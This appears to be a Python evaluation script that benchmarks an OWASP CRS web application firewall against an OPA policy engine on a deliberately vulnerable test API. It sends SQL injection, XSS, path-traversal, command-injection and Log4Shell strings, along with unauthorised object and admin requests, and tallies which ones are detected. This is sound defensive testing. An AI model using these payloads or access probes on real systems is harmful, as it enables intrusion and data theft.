"""D8: OWASP CRS (DetectionOnly) vs the PDP. 50 requests per class + 200 legitimate ones. WAF audit is read from the waf container log.
A CRS hit = at least one rule matched, not counting the aggregate score rules (949*, 959*, 980*)."""
import sys; sys.path.insert(0, __file__.rsplit('/',1)[0]); from evallib import *
import collections
from urllib.parse import quote
K = ['kubectl','--context','ctx-aws','-n','crapi']; ATT, OWN = 'testuser02', ['victim13','victim14','victim15']
INJ = ["1' OR '1'='1","1; DROP TABLE users--","' UNION SELECT NULL,username,password FROM user_login--","<script>alert(document.cookie)</script>","<img src=x onerror=alert(1)>","../../../../etc/passwd","..%2f..%2f..%2fetc%2fshadow","; cat /etc/passwd","$(id)","${jndi:ldap://x.invalid/a}"]
ck = login(ATT); ids = []
for u in OWN:
    c = login(u); v = json.loads(call(c, 'GET', '/identity/api/v2/vehicle/vehicles')['body']); ids += [x['uuid'] for x in v]
ADM = [('DELETE','/identity/api/v2/admin/videos/999999'),('PUT','/workshop/api/management/shop/orders/999999'),('POST','/workshop/api/management/users/all'),('GET','/workshop/api/management/users/all')]
B = ['/workshop/api/shop/products','/community/api/v2/community/posts/recent','/identity/api/v2/user/dashboard']
own = login('testuser01')
CLS = {'chen_ma': (ck, lambda i: ('GET', f'{B[i//10 % 3]}?q={quote(INJ[i % 10])}&p={i//10}', None)), 'chua_stepup': (ck, lambda i: ('POST','/workshop/api/shop/orders','{"product_id":999999,"quantity":1}')),
       'BFLA': (ck, lambda i: ADM[i % 4] + (('{}',) if i % 4 != 3 else (None,))), 'BOLA': (ck, lambda i: ('GET', f'/identity/api/v2/vehicle/{ids[i % len(ids)]}/location', None)),
       'hop_le': (own, lambda i: ('GET', ['/identity/api/v2/user/dashboard','/identity/api/v2/vehicle/vehicles','/workshop/api/shop/products','/community/api/v2/community/posts/recent?limit=10','/workshop/api/shop/orders/all','/workshop/api/mechanic/'][i % 6], None) if i % 10 else ('POST','/community/api/v2/community/posts', json.dumps(dict(title='Hoi ve bao duong xe', content='Xe chay 20.000 km thi nen thay dau gi?'))))}
only = sys.argv[1:] or list(CLS); O = ev(os.environ.get('D8_OUT','D8'))
for name in only:
    cookie, gen = CLS[name]; n = 200 if name == 'hop_le' else 50; conn = Conn(); rows = []; t0 = time.time()
    for i in range(n):
        m, p, b = gen(i); r = call(cookie, m, p, b, conn=conn)
        if r['status'] == 0: conn = Conn(); r = call(cookie, m, p, b, conn=conn)
        rows.append(dict(i=i, method=m, path=p, status=r['status'], start=r['start'], end=r['start']+r['ms']/1000)); time.sleep(.3)
    t1 = time.time(); time.sleep(5)
    A = []
    for l in subprocess.run(K+['logs','deploy/waf','-c','waf',f'--since={int(t1-t0)+20}s'], capture_output=True, text=True).stdout.splitlines():
        if '"transaction"' not in l: continue
        d = json.loads(l)['transaction']; h = {k.lower(): v for k, v in d['request']['headers'].items()}; ts = float(d['unique_id'].split('.')[0][:12])/100
        A.append(dict(t=ts, m=d['request']['method'], uri=d['request']['uri'], rid=h.get('x-request-id'), code=d['response']['http_code'], rules=[x['details']['ruleId'] for x in d['messages']]))
    env = {}
    for l in subprocess.run(K+['logs','deploy/waf','-c','istio-proxy',f'--since={int(t1-t0)+20}s'], capture_output=True, text=True).stdout.splitlines():
        if l.startswith('{') and '"inbound|8080||"' in l: d = json.loads(l); env.setdefault((d['method'], d['path']), []).append((d['timestamp'], d['trace_id'], d['response_code']))
    import datetime
    used = set()
    for r in rows:                      # request id of each call from the waf sidecar log (same method+path+start time)
        c = [(abs(datetime.datetime.fromisoformat(t.replace('Z','+00:00')).timestamp() - r['start']), rid) for t, rid, _ in env.get((r['method'], r['path']), []) if rid not in used]; c = [x for x in c if x[0] < 2]
        r['rid'] = min(c)[1] if c else None; used.add(r['rid']); r['crs'] = sorted({x for a in A if a['rid'] == r['rid'] and r['rid'] for x in a['rules'] if not x.startswith(('949','959','980'))}); r['audited'] = any(a['rid'] == r['rid'] for a in A)
    rid = {r['rid'] for r in rows if r['rid']}
    pdp = set()
    for c in ('ctx-aws','ctx-openstack'):
        for pod in subprocess.run(['kubectl','--context',c,'-n','crapi','get','pod','-l','app=opa','-o','name'], capture_output=True, text=True).stdout.split():
            for l in subprocess.run(['kubectl','--context',c,'-n','crapi','logs',pod,'-c','opa',f'--since={int(t1-t0)+20}s'], capture_output=True, text=True).stdout.splitlines():
                if '"allowed":false' in l: pdp.add(json.loads(l)['input']['attributes']['request']['http'].get('headers', {}).get('x-request-id'))
    for r in rows: r['opa_denied'] = r['rid'] in pdp; r['zt_denied'] = r['status'] in (401, 403)
    (O/f'{name}.json').write_text(json.dumps(rows, indent=1)); k = sum(bool(r['crs']) for r in rows)
    print(name, 'n', n, 'matched id', sum(bool(r['rid']) for r in rows), 'CRS hit', k, 'OPA denied', sum(r['opa_denied'] for r in rows), 'denied by BFF/OPA', sum(r['zt_denied'] for r in rows), 'status', dict(collections.Counter(r['status'] for r in rows)), 'rules', collections.Counter(x for r in rows for x in r['crs']).most_common(6), flush=True)
    log_run(os.environ.get('D8_OUT','D8')+'-'+name, 'testuser02' if name != 'hop_le' else 'testuser01', t0, t1, n, [r['rid'] for r in rows], crs=k)
